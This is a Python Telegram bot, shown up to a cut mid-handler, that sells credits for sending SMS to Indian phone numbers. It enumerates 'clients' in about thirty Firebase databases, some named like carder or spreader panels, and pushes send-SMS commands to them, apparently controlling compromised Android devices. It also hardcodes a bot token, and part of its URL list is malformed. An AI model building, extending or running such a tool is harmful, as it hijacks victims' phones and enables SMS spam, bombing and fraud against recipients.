#!/usr/bin/env python3
# 🔥 CUSTOM B - PREMIUM SMS BOT 🔥
# Owner: @FLU00123 | Channel: @FLU00123

import re
import os
import requests
import json
import sqlite3
import random
import string
import time
import asyncio
import logging
from datetime import datetime
from telegram import Update, InlineKeyboardButton, InlineKeyboardMarkup, KeyboardButton, ReplyKeyboardMarkup
from telegram.ext import Application, CommandHandler, CallbackQueryHandler, ContextTypes, MessageHandler, filters

# ============================
# LOGGING
# ============================
logging.basicConfig(
    format="%(asctime)s - %(levelname)s - %(message)s",
    level=logging.INFO
)
logger = logging.getLogger(__name__)

# ============================
# CONFIG
# ============================
TOKEN = '8965660843:AAFmMnSMsRZV04SxIxFdFx9VVC-GB6EZLHc'  # 🔥 CHANGE THIS
OWNER_ID = 7771172460  # 🔥 CHANGE TO YOUR USER ID

BOT_VERSION = "v3.2-PREMIUM"
BOT_OWNER = "@nobi4t111"
BOT_CHANNEL = "@FLU00123"

UPI_ID = "your-upi@fam"
UPI_NAME = "Your Name"

REFERRAL_REWARD = 50
DAILY_BONUS = 10
WELCOME_BONUS = 50

# ============================
# FIREBASE URLS
# ============================
FIREBASE_URLS = [
    "https://hood-4ba1e-default-rtdb.firebaseio.com",
    "https://lucifer-spreader-default-rtdb.firebaseio.com",
    "https://totla-axis-default-rtdb.firebaseio.com",
    "https://bulbul8084-9a5df-default-rtdb.firebaseio.com",
    "https://ravan-98ef1-default-rtdb.firebaseio.com",
    "https://nisha-randi-default-rtdb.firebaseio.com",
    "https://gren-ff2af-default-rtdb.firebaseio.com",
    "https://i-am-subhu-default-rtdb.firebaseio.com",
    "https://privatesok-59944-default-rtdb.firebaseio.com",
    "https://suparhirokabhay-default-rtdb.firebaseio.com",
    "https://yqhwy-2fb47-default-rtdb.firebaseio.com",
    "https://update-cf7a9-default-rtdb.firebaseio.com",
    "https://carderpanel-default-rtdb.firebaseio.com",
    "https://anudg-21c1c-default-rtdb.firebaseio.com",
    "https://suwer-64cd1-default-rtdb.firebaseio.com",
    "https://amoyu-af062-default-rtdb.firebaseio.com",
    "https://ankur-bdcc9-default-rtdb.firebaseio.com",
    "https://afroar-66af-default-rtdb.firebaseio.com",
    "https://gandhi-ji-1-default-rtdb.asia-southeast1.firebasedatabase.app",
    "https://youbabu-default-rtdb.firebaseio.com"
    "https://carderpanel-default-rtdb.firebaseio.com"
    "https://sada-bcbcd-default-rtdb.firebaseio.com"
    "https://gopibeta98-default-rtdb.firebaseio.com"
    "https://surya-917b9-default-rtdb.firebaseio.com"
    "https://happy-1cbfb-default-rtdb.firebaseio.com"
    "https://suwer-64cd1-default-rtdb.firebaseio.com"
    "https://ajesg-633ad-default-rtdb.asia-southeast1.firebasedatabase.app"
    "https://pm13-3f80f-default-rtdb.asia-southeast1.firebasedatabase.app"
    "https://navin-9fb56-default-rtdb.firebaseio.com"
    "https://yohichahiye-default-rtdb.firebaseio.com"
    "https://youbabu-default-rtdb.firebaseio.com"
    "https://gandhi-ji-1-default-rtdb.asia-southeast1.firebasedatabase.app"
    "https://afroar-66af-default-rtdb.firebaseio.com"
    "https://ritesh0001-ea582-default-rtdb.firebaseio.com",
]

# ============================
# DATABASE
# ============================
DB_PATH = "bot_data.db"

def init_db():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    
    c.execute('''CREATE TABLE IF NOT EXISTS users (
        user_id INTEGER PRIMARY KEY, 
        credits INTEGER DEFAULT 5, 
        total_sent INTEGER DEFAULT 0,
        referrer_id INTEGER,
        referral_code TEXT UNIQUE,
        joined_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
        is_admin INTEGER DEFAULT 0,
        total_earned INTEGER DEFAULT 0,
        total_spent INTEGER DEFAULT 0
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS referrals (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        referrer_id INTEGER,
        referred_id INTEGER,
        reward_given INTEGER DEFAULT 0,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS banned_users (
        user_id INTEGER PRIMARY KEY, 
        banned_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP, 
        banned_by INTEGER,
        reason TEXT
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS payments (
        id INTEGER PRIMARY KEY AUTOINCREMENT, 
        user_id INTEGER, 
        amount INTEGER, 
        credits_given INTEGER, 
        transaction_id TEXT, 
        screenshot_id TEXT, 
        status TEXT DEFAULT 'pending', 
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
        approved_by INTEGER,
        approved_at TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS user_history (
        id INTEGER PRIMARY KEY AUTOINCREMENT, 
        user_id INTEGER, 
        action TEXT, 
        details TEXT, 
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS sms_logs (
        id INTEGER PRIMARY KEY AUTOINCREMENT, 
        user_id INTEGER, 
        number TEXT, 
        message TEXT, 
        count INTEGER DEFAULT 1,
        status TEXT, 
        device_id TEXT, 
        sent_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS redeem_codes (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        code TEXT UNIQUE,
        reward INTEGER DEFAULT 10,
        used_by INTEGER,
        used_at TIMESTAMP,
        created_by INTEGER,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP,
        is_used INTEGER DEFAULT 0,
        max_uses INTEGER DEFAULT 1,
        used_count INTEGER DEFAULT 0
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS admins (
        user_id INTEGER PRIMARY KEY,
        added_by INTEGER,
        added_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS credit_transactions (
        id INTEGER PRIMARY KEY AUTOINCREMENT,
        user_id INTEGER,
        amount INTEGER,
        type TEXT,
        description TEXT,
        created_at TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    c.execute('''CREATE TABLE IF NOT EXISTS daily_bonus (
        user_id INTEGER PRIMARY KEY,
        last_claimed TIMESTAMP DEFAULT CURRENT_TIMESTAMP
    )''')
    
    conn.commit()
    conn.close()
    print("✅ Database initialized.")

init_db()

# ============================
# DATABASE FUNCTIONS
# ============================
def get_user_credits(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT credits FROM users WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return row[0]
    return 5

def get_user_stats(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT credits, total_sent, joined_at, is_admin FROM users WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    if row:
        return row[0], row[1], row[2], row[3]
    return 5, 0, datetime.now().strftime("%d/%m/%Y %H:%M"), 0

def add_credits_fast(user_id, amount):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?", (amount, user_id))
    conn.commit()
    conn.close()

def deduct_credits_fast(user_id, amount):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE users SET credits = credits - ? WHERE user_id = ? AND credits >= ?", 
              (amount, user_id, amount))
    affected = c.rowcount
    conn.commit()
    conn.close()
    return affected > 0

def is_admin_fast(user_id):
    if user_id == OWNER_ID:
        return True
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT user_id FROM admins WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    return row is not None

def is_banned_fast(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT user_id FROM banned_users WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    return row is not None

def add_new_user_fast(user_id, referrer_id=None):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT user_id FROM users WHERE user_id = ?", (user_id,))
    if c.fetchone():
        conn.close()
        return
    
    code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
    while True:
        c.execute("SELECT user_id FROM users WHERE referral_code = ?", (code,))
        if not c.fetchone():
            break
        code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=6))
    
    is_admin = 1 if user_id == OWNER_ID else 0
    c.execute("INSERT INTO users (user_id, credits, referrer_id, referral_code, is_admin) VALUES (?, ?, ?, ?, ?)",
              (user_id, 5 + WELCOME_BONUS, referrer_id, code, is_admin))
    conn.commit()
    conn.close()
    
    if referrer_id and referrer_id != user_id:
        conn2 = sqlite3.connect(DB_PATH)
        c2 = conn2.cursor()
        c2.execute("SELECT id FROM referrals WHERE referrer_id = ? AND referred_id = ?",
                   (referrer_id, user_id))
        if not c2.fetchone():
            c2.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?",
                       (REFERRAL_REWARD, referrer_id))
            c2.execute("INSERT INTO referrals (referrer_id, referred_id, reward_given) VALUES (?, ?, ?)",
                       (referrer_id, user_id, REFERRAL_REWARD))
            conn2.commit()
        conn2.close()

def get_referral_code_fast(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT referral_code FROM users WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    return row[0] if row else None

def get_referral_stats_fast(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*), SUM(reward_given) FROM referrals WHERE referrer_id = ?", (user_id,))
    row = c.fetchone()
    conn.close()
    return row[0] if row[0] else 0, row[1] if row[1] else 0

def log_action_fast(user_id, action, details=""):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''INSERT INTO user_history (user_id, action, details) VALUES (?, ?, ?)''',
              (user_id, action, details))
    conn.commit()
    conn.close()

def get_all_users_count_fast():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT COUNT(*) FROM users")
    count = c.fetchone()[0]
    conn.close()
    return count

def get_total_sms_fast():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT SUM(total_sent) FROM users")
    row = c.fetchone()
    conn.close()
    return row[0] if row[0] else 0

def update_user_sent_fast(user_id, count):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("UPDATE users SET total_sent = total_sent + ? WHERE user_id = ?", (count, user_id))
    conn.commit()
    conn.close()

def create_redeem_code_fast(reward, max_uses, created_by):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
    while True:
        c.execute("SELECT id FROM redeem_codes WHERE code = ?", (code,))
        if not c.fetchone():
            break
        code = ''.join(random.choices(string.ascii_uppercase + string.digits, k=8))
    c.execute("INSERT INTO redeem_codes (code, reward, created_by, max_uses) VALUES (?, ?, ?, ?)",
              (code, reward, created_by, max_uses))
    conn.commit()
    conn.close()
    return code

def use_redeem_code_fast(user_id, code):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT id, reward, is_used, max_uses, used_count FROM redeem_codes WHERE code = ?", (code,))
    row = c.fetchone()
    if not row:
        conn.close()
        return False, "Invalid code"
    if row[2] == 1:
        conn.close()
        return False, "Code already used"
    if row[4] >= row[3]:
        conn.close()
        return False, "Code limit reached"
    c.execute("UPDATE redeem_codes SET used_count = used_count + 1, used_by = ?, used_at = CURRENT_TIMESTAMP WHERE id = ?",
              (user_id, row[0]))
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?", (row[1], user_id))
    conn.commit()
    conn.close()
    return True, row[1]

def get_pending_payments_fast():
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT id, user_id, amount, credits_given, transaction_id, created_at FROM payments WHERE status = 'pending' ORDER BY created_at DESC")
    rows = c.fetchall()
    conn.close()
    return rows

def approve_payment_fast(payment_id, admin_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT user_id, credits_given FROM payments WHERE id = ? AND status = 'pending'", (payment_id,))
    row = c.fetchone()
    if row:
        user_id, credits = row
        c.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?", (credits, user_id))
        c.execute("UPDATE payments SET status = 'approved', approved_by = ?, approved_at = CURRENT_TIMESTAMP WHERE id = ?", 
                  (admin_id, payment_id))
        conn.commit()
        conn.close()
        return True, user_id, credits
    conn.close()
    return False, None, None

def ban_user_fast(user_id, admin_id, reason="No reason"):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("INSERT OR IGNORE INTO banned_users (user_id, banned_by, reason) VALUES (?, ?, ?)",
              (user_id, admin_id, reason))
    conn.commit()
    conn.close()
    return True

def unban_user_fast(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("DELETE FROM banned_users WHERE user_id = ?", (user_id,))
    affected = c.rowcount
    conn.commit()
    conn.close()
    return affected > 0

def transfer_credits_fast(from_user, to_user, amount):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT credits FROM users WHERE user_id = ?", (from_user,))
    row = c.fetchone()
    if not row or row[0] < amount:
        conn.close()
        return False, "Insufficient credits"
    c.execute("SELECT user_id FROM users WHERE user_id = ?", (to_user,))
    if not c.fetchone():
        conn.close()
        return False, "User not found"
    c.execute("UPDATE users SET credits = credits - ? WHERE user_id = ?", (amount, from_user))
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?", (amount, to_user))
    conn.commit()
    conn.close()
    return True, "Success"

def claim_daily_bonus_fast(user_id):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute("SELECT last_claimed FROM daily_bonus WHERE user_id = ?", (user_id,))
    row = c.fetchone()
    if row:
        last_claimed = datetime.strptime(row[0], "%Y-%m-%d %H:%M:%S")
        if (datetime.now() - last_claimed).total_seconds() < 86400:
            conn.close()
            return False, "Already claimed"
    c.execute("INSERT OR REPLACE INTO daily_bonus (user_id, last_claimed) VALUES (?, CURRENT_TIMESTAMP)", (user_id,))
    c.execute("UPDATE users SET credits = credits + ? WHERE user_id = ?", (DAILY_BONUS, user_id))
    conn.commit()
    conn.close()
    return True, DAILY_BONUS

def get_credit_transactions_fast(user_id, limit=10):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''SELECT amount, type, description, created_at FROM credit_transactions 
                 WHERE user_id = ? ORDER BY id DESC LIMIT ?''', (user_id, limit))
    rows = c.fetchall()
    conn.close()
    return rows

def log_sms_fast(user_id, number, message, count, status, device_id=""):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''INSERT INTO sms_logs (user_id, number, message, count, status, device_id)
                 VALUES (?, ?, ?, ?, ?, ?)''', (user_id, number, message[:50], count, status, device_id))
    conn.commit()
    conn.close()

def get_sms_logs_fast(user_id, limit=10):
    conn = sqlite3.connect(DB_PATH)
    c = conn.cursor()
    c.execute('''SELECT number, message, count, status, device_id, sent_at FROM sms_logs
                 WHERE user_id = ? ORDER BY id DESC LIMIT ?''', (user_id, limit))
    rows = c.fetchall()
    conn.close()
    return rows

# ============================
# FIREBASE HELPERS
# ============================
def get_all_devices_fast():
    devices = []
    for url in FIREBASE_URLS:
        try:
            response = requests.get(f"{url}/clients.json", timeout=2)
            if response.status_code == 200:
                data = response.json()
                if data and isinstance(data, dict):
                    devices.extend(list(data.keys()))
        except:
            continue
    return list(set(devices))[:30]

def firebase_put_fast(url, path, data):
    try:
        full_url = f"{url.rstrip('/')}/{path}.json"
        response = requests.put(full_url, json=data, timeout=2)
        return response.status_code in (200, 201)
    except:
        return False

def check_delivery_fast(url, device_id):
    try:
        check_url = f"{url}/clients/{device_id}/webhookEvent/sendSms.json"
        response = requests.get(check_url, timeout=1)
        if response.status_code == 200:
            data = response.json()
            if data and data.get('isSended') == True:
                return True
        return False
    except:
        return False

def generate_otp(length=6):
    return ''.join(random.choices(string.digits, k=length))

def validate_phone_number(number):
    number = number.strip()
    if not number.startswith('+91'):
        return False, "❌ Number must start with +91"
    remaining = number[3:]
    if not remaining.isdigit():
        return False, "❌ Only digits allowed after +91"
    if len(remaining) != 10:
        return False, f"❌ Enter exactly 10 digits after +91 (you entered {len(remaining)})"
    return True, "✅ Valid number"

# ============================
# KEYBOARDS
# ============================
def get_main_keyboard():
    keyboard = [
        [KeyboardButton("🚀 SEND SMS")],
        [KeyboardButton("📊 STATS"), KeyboardButton("💰 CREDITS")],
        [KeyboardButton("🔗 REFER"), KeyboardButton("🎁 REDEEM")],
        [KeyboardButton("📜 HISTORY"), KeyboardButton("💳 BUY CREDITS")],
        [KeyboardButton("🔄 TRANSFER"), KeyboardButton("📈 TRANSACTIONS")],
        [KeyboardButton("🎯 DAILY BONUS"), KeyboardButton("ℹ️ INFO")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

def get_admin_keyboard():
    keyboard = [
        [KeyboardButton("👑 ADMIN")],
        [KeyboardButton("🚀 SEND SMS")],
        [KeyboardButton("📊 STATS"), KeyboardButton("💰 CREDITS")],
        [KeyboardButton("🔗 REFER"), KeyboardButton("🎁 REDEEM")],
        [KeyboardButton("📜 HISTORY"), KeyboardButton("💳 BUY CREDITS")],
        [KeyboardButton("🔄 TRANSFER"), KeyboardButton("📈 TRANSACTIONS")],
        [KeyboardButton("🎯 DAILY BONUS"), KeyboardButton("ℹ️ INFO")]
    ]
    return ReplyKeyboardMarkup(keyboard, resize_keyboard=True)

# ============================
# BOT START
# ============================
async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    
    if is_banned_fast(user_id):
        await update.message.reply_text("❌ You are banned.")
        return

    referrer_id = None
    if context.args and len(context.args) > 0:
        payload = context.args[0]
        if payload.startswith("ref_"):
            try:
                referrer_id = int(payload.split("_")[1])
            except:
                pass

    add_new_user_fast(user_id, referrer_id)
    credits, total_sent, joined, is_admin = get_user_stats(user_id)
    devices = len(get_all_devices_fast())
    users = get_all_users_count_fast()
    total_sms = get_total_sms_fast()

    welcome = f"""🔥 **CUSTOM B** 🔥
{users} monthly users

╔══════════════════════════════════════╗
║  👤 ROLE : {'ADMIN' if is_admin else 'FREE USER'}                ║
║  💰 CREDITS : `{credits}`              ║
║  📤 USES : `{total_sent}`              ║
║  📡 APIS : `{len(FIREBASE_URLS)}` FIREBASE(S) ║
║  📱 SCANNER : `{devices}` DEVICES     ║
╚══════════════════════════════════════╝

🚀 **TAP SEND SMS TO START** 🚀"""

    keyboard = get_admin_keyboard() if is_admin else get_main_keyboard()
    await update.message.reply_text(welcome, parse_mode="HTML", reply_markup=keyboard)

# ============================
# HANDLE TEXT
# ============================
async def handle_text(update: Update, context: ContextTypes.DEFAULT_TYPE):
    user_id = update.effective_user.id
    text = update.message.text

    if is_banned_fast(user_id):
        await update.message.reply_text("❌ You are banned.")
        return

    step = context.user_data.get('step')
    admin_step = context.user_data.get('admin_step')
    recharge_step = context.user_data.get('recharge_step')

    # ==================== ADMIN STEPS ====================
    if admin_step == 'redeem_code':
        try:
            reward = int(text.strip())
            if reward < 1 or reward > 10000:
                await update.message.reply_text("❌ Amount must be between 1 and 10000!")
                return
            context.user_data['admin_redeem_reward'] = reward
            await update.message.reply_text("📝 How many times can this code be used? (1-100):")
            context.user_data['admin_step'] = 'redeem_max_uses'
        except ValueError:
            await update.message.reply_text("❌ Please enter a valid number!")
        return

    if admin_step == 'redeem_max_uses':
        try:
            max_uses = int(text.strip())
            if max_uses < 1 or max_uses > 100:
                await update.message.reply_text("❌ Max uses must be between 1 and 100!")
                return
            reward = context.user_data.get('admin_redeem_reward', 10)
            code = create_redeem_code_fast(reward, max_uses, user_id)
            await update.message.reply_text(
                f"✅ **Redeem Code Created!**\n"
                f"🔑 Code: `{code}`\n"
                f"🎁 Reward: `{reward}` credits\n"
                f"📊 Max Uses: `{max_uses}`",
                parse_mode="HTML"
            )
            context.user_data.pop('admin_step', None)
            context.user_data.pop('admin_redeem_reward', None)
        except ValueError:
            await update.message.reply_text("❌ Please enter a valid number!")
        return

    if admin_step == 'add_credits_user':
        try:
            parts = text.strip().split()
            if len(parts) < 2:
                await update.message.reply_text("❌ Format: `<user_id> <amount>`")
                return
            target = int(parts[0])
            amount = int(parts[1])
            if amount <= 0:
                await update.message.reply_text("❌ Amount must be greater than 0!")
                return
            add_credits_fast(target, amount)
            new_balance = get_user_credits(target)
            await update.message.reply_text(
                f"💰 **Credits Added!**\n"
                f"🎉 {amount} credits added to user {target}\n"
                f"💳 New Balance: `{new_balance}`",
                parse_mode="HTML"
            )
            try:
                await context.application.bot.send_message(
                    target,
                    f"💰 **Credits Added!**\n🎉 {amount} credits added!\n💳 Balance: `{new_balance}`",
                    parse_mode="HTML"
                )
            except:
                pass
            context.user_data.pop('admin_step', None)
        except ValueError:
            await update.message.reply_text("❌ Invalid input!")
        return

    if admin_step == 'add_admin':
        try:
            target = int(text.strip())
            if target == OWNER_ID:
                await update.message.reply_text("❌ Owner is already admin.")
                return
            conn = sqlite3.connect(DB_PATH)
            c = conn.cursor()
            c.execute("INSERT OR IGNORE INTO admins (user_id, added_by) VALUES (?, ?)", (target, user_id))
            c.execute("UPDATE users SET is_admin = 1 WHERE user_id = ?", (target,))
            conn.commit()
            conn.close()
            await update.message.reply_text(f"✅ User `{target}` is now admin!")
            context.user_data.pop('admin_step', None)
        except ValueError:
            await update.message.reply_text("❌ Invalid User ID!")
        return

    if admin_step == 'ban_user':
        try:
            parts = text.strip().split()
            target = int(parts[0])
            reason = " ".join(parts[1:]) if len(parts) > 1 else "No reason"
            if target == OWNER_ID or is_admin_fast(target):
                await update.message.reply_text("❌ Cannot ban an admin!")
                return
            ban_user_fast(target, user_id, reason)
            await update.message.reply_text(f"🚫 User `{target}` banned!\nReason: {reason}", parse_mode="HTML")
            context.user_data.pop('admin_step', None)
        except ValueError:
            await update.message.reply_text("❌ Invalid User ID!")
        return

    if admin_step == 'unban_user':
        try:
            target = int(text.strip())
            if unban_user_fast(target):
                await update.message.reply_text(f"🔓 User `{target}` unbanned!")
            else:
                await update.message.reply_text("❌ User was not banned.")
            context.user_data.pop('admin_step', None)
        except ValueError:
            await update.message.reply_text("❌ Invalid User ID!")
        return

    if admin_step == 'broadcast':
        msg = text.strip()
        if not msg:
            await update.message.reply_text("❌ Message cannot be empty.")
            return

        conn = sqlite3.connect(DB_PATH)
        c = conn.cursor()
        c.execute("SELECT user_id FROM users")
        users = c.fetchall()
        conn.close()

        sent = 0
        progress = await update.message.reply_text(f"📤 Broadcasting to {len(users)} users...")

        for uid in users:
            try:
                await context.application.bot.send_message(uid[0], f"📢 **ANNOUNCEMENT**\n\n{msg}", parse_mode="HTML")
                sent += 1
            except:
                pass
            await asyncio.sleep(0.02)

        await progress.edit_text(f"✅ Broadcast Complete!\n✅ Sent: `{sent}`\n❌ Failed: `{len(users) - sent}`", parse_mode="HTML")
        context.user_data.pop('admin_step', None)
        return

    # ==================== RECHARGE STEPS ====================
    if recharge_step == 'payment':
        if update.message.photo:
            file_id = update.message.photo[-1].file_id
            credits = context.user_data.get('recharge_credits', 0)
            amount = context.user_data.get('recharge_amount', 0)
            if credits == 0:
                await update.message.reply_text("❌ Session expired.")
                return
            conn = sqlite3.connect(DB_PATH)
            c = conn.cursor()
            c.execute('''INSERT INTO payments (user_id, amount, credits_given, screenshot_id, status) 
                         VALUES (?, ?, ?, ?, 'pending')''',
                      (user_id, amount, credits, file_id))
            payment_id = c.lastrowid
            conn.commit()
            conn.close()
            await update.message.reply_text(f"✅ Screenshot received! Payment ID: #{payment_id}")
            try:
                await context.application.bot.send_message(OWNER_ID, f"📥 New Payment\nUser: {user_id}\nAmount: ₹{amount}\nCredits: {credits}")
            except:
                pass
            context.user_data.pop('recharge_step', None)
            context.user_data.pop('recharge_credits', None)
            context.user_data.pop('recharge_amount', None)
            return
        elif text and not text.startswith('/'):
            txn_id = text.strip()
            credits = context.user_data.get('recharge_credits', 0)
            amount = context.user_data.get('recharge_amount', 0)
            if credits == 0:
                await update.message.reply_text("❌ Session expired.")
                return
            conn = sqlite3.connect(DB_PATH)
            c = conn.cursor()
            c.execute('''INSERT INTO payments (user_id, amount, credits_given, transaction_id, status) 
                         VALUES (?, ?, ?, ?, 'pending')''',
                      (user_id, amount, credits, txn_id))
            payment_id = c.lastrowid
            conn.commit()
            conn.close()
            await update.message.reply_text(f"✅ Transaction ID received!\nPayment ID: #{payment_id}")
            try:
                await context.application.bot.send_message(OWNER_ID, f"📥 New Payment\nUser: {user_id}\nAmount: ₹{amount}\nCredits: {credits}\nTxn: {txn_id}")
            except:
                pass
            context.user_data.pop('recharge_step', None)
            context.user_data.pop('recharge_credits', None)
            context.user_data.pop('recharge_amount', None)
            return
        return

    # ==================== USER STEPS ====================
    
    # ✅ CANCEL - Home Page Return
    if text == "❌ CANCEL" or text == "❌ Cancel" or text == "/cancel":
        context.user_data.pop('step', None)
        context.user_data.pop('number', None)
        context.user_data.pop('message', None)
        context.user_data.pop('speed', None)
        context.user_data.pop('stop_sending', None)
        context.user_data.pop('transfer_target', None)
        credits, total_sent, joined, is_admin = get_user_stats(user_id)
        devices = len(get_all_devices_fast())
        users = get_all_users_count_fast()
        total_sms = get_total_sms_fast()
        
        welcome = f"""🔥 **CUSTOM B** 🔥
{users} monthly users

╔══════════════════════════════════════╗
║  👤 ROLE : {'ADMIN' if is_admin else 'FREE USER'}                ║
║  💰 CREDITS : `{credits}`              ║
║  📤 USES : `{total_sent}`              ║
║  📡 APIS : `{len(FIREBASE_URLS)}` FIREBASE(S) ║
║  📱 SCANNER : `{devices}` DEVICES     ║
╚══════════════════════════════════════╝

🚀 **TAP SEND SMS TO START** 🚀"""
        
        keyboard = get_admin_keyboard() if is_admin else get_main_keyboard()
        await update.message.reply_text(
            "❌ **Cancelled!**\n\n" + welcome,
            parse_mode="HTML",
            reply_markup=keyboard
        )
        return

    if step == 'transfer_user':
        try:
            target_user = int(text.strip())
            context.user_data['transfer_target'] = target_user
            credits = get_user_credits(user_id)
            max_transfer = credits // 2
            await update.message.reply_text(
                f"💸 **Transfer Credits**\n"
                f"─" * 20 + "\n"
                f"💰 Your Credits: `{credits}`\n"
                f"⚠️ Max Transfer: `{max_transfer}`\n\n"
                f"📝 **STEP 2/2:** Enter amount:\n\n"
                f"❌ Type `/cancel` to cancel.",
                parse_mode="HTML"
            )
            context.user_data['step'] = 'transfer_amount'
        except ValueError:
            await update.message.reply_text("❌ Invalid User ID!")
        return

    if step == 'transfer_amount':
        try:
            amount = int(text.strip())
            target_user = context.user_data.get('transfer_target')
            credits = get_user_credits(user_id)
            if amount <= 0:
                await update.message.reply_text("❌ Amount must be greater than 0.")
                return
            if amount > credits // 2:
                await update.message.reply_text(f"❌ Max transfer: `{credits // 2}`", parse_mode="HTML")
                return
            success, msg = transfer_credits_fast(user_id, target_user, amount)
            if success:
                await update.message.reply_text(
                    f"✅ **Transfer Successful!**\n"
                    f"📤 Sent `{amount}` credits to user `{target_user}`\n"
                    f"💰 Remaining: `{credits - amount}`",
                    parse_mode="HTML"
                )
            else:
                await update.message.reply_text(f"❌ {msg}")
            context.user_data.pop('step', None)
            context.user_data.pop('transfer_target', None)
        except ValueError:
            await update.message.reply_text("❌ Invalid amount!")
        return

    if step == 'redeem':
        code = text.strip().upper()
        success, result = use_redeem_code_fast(user_id, code)
        if success:
            credits = get_user_credits(user_id)
            await update.message.reply_text(
                f"🎁 **Redeem Successful!**\n"
                f"✅ Code: `{code}`\n"
                f"🎁 +{result} credits\n"
                f"💰 Balance: `{credits}`",
                parse_mode="HTML"
            )
        else:
            await update.message.reply_text(f"❌ {result}")
        context.user_data.pop('step', None)
        return

    if step == 'number':
        number = text.strip()
        valid, msg = validate_phone_number(number)
        if not valid:
            await update.message.reply_text(f"{msg}\n\n📞 Format: +919876543210")
            return
        context.user_data['number'] = number
        context.user_data['step'] = 'message'
        await update.message.reply_text(
            f"📝 **STEP 2/4 — MESSAGE**\n\n"
            f"Jo message bhejna hai woh type karo:\n\n"
            f"❌ Type `/cancel` to cancel.",
            parse_mode="HTML"
        )
        return

    if step == 'message':
        msg_text = text.strip()
        if not msg_text:
            await update.message.reply_text("❌ Message cannot be empty.")
            return
        context.user_data['message'] = msg_text
        context.user_data['step'] = 'speed'
        
        keyboard = InlineKeyboardMarkup([
            [InlineKeyboardButton("⚡ FAST", callback_data="speed_fast")],
            [InlineKeyboardButton("⏳ MEDIUM", callback_data="speed_medium")],
            [InlineKeyboardButton("🐢 SLOW", callback_data="speed_slow")],
            [InlineKeyboardButton("❌ CANCEL", callback_data="cancel_sms")]
        ])
        await update.message.reply_text(
            f"✅ Message saved!\n\n"
            f"🚀 **STEP 3/4 — SPEED**\n\n"
            f"Sending speed select karein:",
            reply_markup=keyboard
        )
        return

    if step == 'custom_count':
        try:
            count = int(text.strip())
            if count <= 0:
                await update.message.reply_text("❌ Count must be greater than 0!")
                return
            await process_sms_custom(update, context, count)
        except ValueError:
            await update.message.reply_text("❌ Please enter a valid number!")
        return

    # ==================== MAIN MENU ====================
    if text == "👑 ADMIN":
        if not is_admin_fast(user_id):
            await update.message.reply_text("⛔ Unauthorized!")
            return
        
        pending = len(get_pending_payments_fast())
        users = get_all_users_count_fast()
        total_sms = get_total_sms_fast()
        devices = len(get_all_devices_fast())
        
        markup = InlineKeyboardMarkup([
            [InlineKeyboardButton("📊 Stats", callback_data="admin_stats")],
